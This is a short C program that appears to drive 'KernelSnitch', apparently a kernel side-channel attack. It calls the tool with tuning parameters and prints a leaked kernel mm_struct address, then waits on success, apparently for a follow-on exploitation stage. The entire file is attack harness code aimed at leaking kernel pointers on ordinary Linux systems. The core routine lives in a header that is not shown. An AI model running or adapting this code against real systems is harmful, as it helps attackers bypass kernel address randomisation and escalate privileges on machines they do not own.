#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include "kernelsnitch/kernelsnitch.h"

int main(void){
  setvbuf(stdout,NULL,_IONBF,0);
  long cpus = sysconf(_SC_NPROCESSORS_ONLN);
  printf("[*] cpus=%ld, starting KernelSnitch\n", cpus);
  size_t r = kernelsnitch_param(0x500, 3, (size_t)(cpus*2), 4, 1, 0);
  printf("[*] RESULT mm_struct = 0x%zx (%s)\n", r, r==(size_t)-1?"NOT FOUND":"FOUND");
  fflush(stdout);
  if(r!=(size_t)-1){ sleep(120); }
  return (r==(size_t)-1)?2:0;
}
